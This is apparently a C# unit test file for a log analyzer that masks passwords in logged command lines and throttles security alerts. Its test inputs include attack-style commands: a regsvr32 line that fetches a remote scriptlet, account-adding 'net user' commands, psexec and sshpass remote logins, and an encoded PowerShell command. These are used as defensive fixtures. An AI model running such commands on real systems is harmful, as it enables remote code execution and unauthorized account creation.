using System;
using System.Diagnostics;
using System.Linq;
using System.Text;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>Wave 10: a password is never shown; the address of the attacker, paths and switches stay readable.</summary>
    public class Wave10SecretTests
    {
        private const string M = "•••";

        [Theory]
        // passwords
        [InlineData(@"net use \\srv\c$ /user:PC\adm Parola", @"net use \\srv\c$ /user:PC\adm " + M)]
        [InlineData("net user /add ana Parola", "net user /add ana " + M)]
        [InlineData(@"cmd /c ""net user ana Parola /add""", @"cmd /c ""net user ana " + M + @" /add""")]
        [InlineData("tool --password=Parola x", "tool --password=" + M + " x")]
        [InlineData("wget --ftp-password Parola ftp://192.0.2.7/a", "wget --ftp-password " + M + " ftp://192.0.2.7/a")]
        [InlineData(@"sc create s binPath= C:\a.exe obj= .\adm password= Parola", @"sc create s binPath= C:\a.exe obj= .\adm password= " + M)]
        [InlineData("Server=db;User Id=sa;Password = Pa ro la;", "Server=db;User Id=sa;Password = " + M + ";")]
        [InlineData("mysql -u root -pParola -h 192.0.2.7", "mysql -u root -p" + M + " -h 192.0.2.7")]
        [InlineData("plink -ssh root@192.0.2.7 -pw Parola", "plink -ssh root@192.0.2.7 -pw " + M)]
        [InlineData("sshpass -pParola ssh -p 2222 root@192.0.2.7", "sshpass -p" + M + " ssh -p 2222 root@192.0.2.7")]
        [InlineData("sshpass -p Parola ssh root@192.0.2.7", "sshpass -p " + M + " ssh root@192.0.2.7")]
        [InlineData(@"psexec \\192.0.2.7 -u LAB\adm -p Parola cmd", @"psexec \\192.0.2.7 -u LAB\adm -p " + M + " cmd")]
        [InlineData("curl -u ana:Parola http://192.0.2.7/a", "curl -u ana:" + M + " http://192.0.2.7/a")]
        [InlineData("ConvertTo-SecureString Parola -AsPlainText -Force", "ConvertTo-SecureString " + M + " -AsPlainText -Force")]
        [InlineData("$p='Parola'; $s = ConvertTo-SecureString $p -AsPlainText -Force", "$p=" + M + "; $s = ConvertTo-SecureString $p -AsPlainText -Force")]
        [InlineData("$c.Password = \"Parola\"", "$c.Password = " + M)]
        [InlineData(@"cmd /c """"C:\a b\x.exe"" -p Parola""", @"cmd /c """"C:\a b\x.exe"" -p " + M + @"""")]
        [InlineData(@"powershell -Command ""net use \\srv\d Parola""", @"powershell -Command ""net use \\srv\d " + M + @"""")]
        // what stays readable
        [InlineData("regsvr32 /s /n -u -i:http://203.0.113.9/a.sct scrobj.dll", "regsvr32 /s /n -u -i:http://203.0.113.9/a.sct scrobj.dll")]
        [InlineData(@"forfiles /p C:\Windows\System32 /m a.exe /c calc.exe", @"forfiles /p C:\Windows\System32 /m a.exe /c calc.exe")]
        [InlineData("forfiles /p logs /m *.log", "forfiles /p logs /m *.log")]
        [InlineData(@"xcopy /p C:\a \\192.0.2.7\b", @"xcopy /p C:\a \\192.0.2.7\b")]
        [InlineData("tool -p http://203.0.113.9/x", "tool -p http://203.0.113.9/x")]
        [InlineData("ssh -p 2222 root@192.0.2.7", "ssh -p 2222 root@192.0.2.7")]
        [InlineData(@"msbuild a.proj /p:Configuration=Release", @"msbuild a.proj /p:Configuration=Release")]
        [InlineData("Get-ChildItem x | Select-Object -PassThru", "Get-ChildItem x | Select-Object -PassThru")]
        [InlineData(@"$path = 'C:\a'; $c = Get-Credential", @"$path = 'C:\a'; $c = Get-Credential")]
        [InlineData(@"net use Z: /delete /y", @"net use Z: /delete /y")]
        public void The_password_is_hidden_and_nothing_else(string input, string expected) => Assert.Equal(expected, EventFacts.Shown(input));

        private static string Encoded(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));

        [Fact]
        public void An_encoded_command_that_holds_a_password_is_hidden_and_one_without_stays()
        {
            var secret = "powershell -enc " + Encoded("net user ana Parola /add");
            Assert.Equal("powershell -enc " + M, EventFacts.Shown(secret));
            var plain = "powershell -enc " + Encoded("Get-Process | Out-Null");
            Assert.Equal(plain, EventFacts.Shown(plain));
            var judged = EventRules.Judge(Started(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", secret))!;
            var all = judged.Explanation + judged.Plain + judged.Item;
            Assert.DoesNotContain("Parola", all);
            Assert.DoesNotContain(Encoded("net user ana Parola /add"), all);
            Assert.Contains("net user ana " + M, all);
        }

        [Theory]
        [InlineData(@"C:\Windows\System32\regsvr32.exe", "regsvr32 /s /n -u -i:http://203.0.113.{0}/a.sct scrobj.dll")]
        [InlineData(@"C:\Windows\System32\net.exe", "net user ana Parola{0} /add")]
        public void A_second_attack_with_another_address_or_password_is_another_alert(string program, string line)
        {
            var (rules, throttle) = (new LiveSecurityMonitoringEngine(), new LiveAlertThrottle());
            var admitted = new[] { 1, 2, 2 }.Count(i => { var e = Started(program, string.Format(line, i)); return throttle.Admit(rules.EvaluateLiveEvent(e)!, e); });
            Assert.Equal(2, admitted);
        }

        [Theory]
        [InlineData("net use ")]
        [InlineData("-p ")]
        [InlineData("$passwordpassword")]
        [InlineData("password= ")]
        [InlineData("://a:")]
        [InlineData("\"")]
        [InlineData("' ")]
        [InlineData("ConvertTo-SecureString ")]
        public void A_hundred_thousand_characters_are_masked_in_linear_time(string piece)
        {
            var text = "cmd /c " + string.Concat(Enumerable.Repeat(piece, 100_000 / piece.Length + 1));
            var clock = Stopwatch.StartNew();
            EventFacts.Shown(text);
            EventFacts.ShownFrom(text, 50_000, 240);
            Assert.True(clock.Elapsed < TimeSpan.FromSeconds(3), $"{clock.Elapsed}");
        }
    }
}
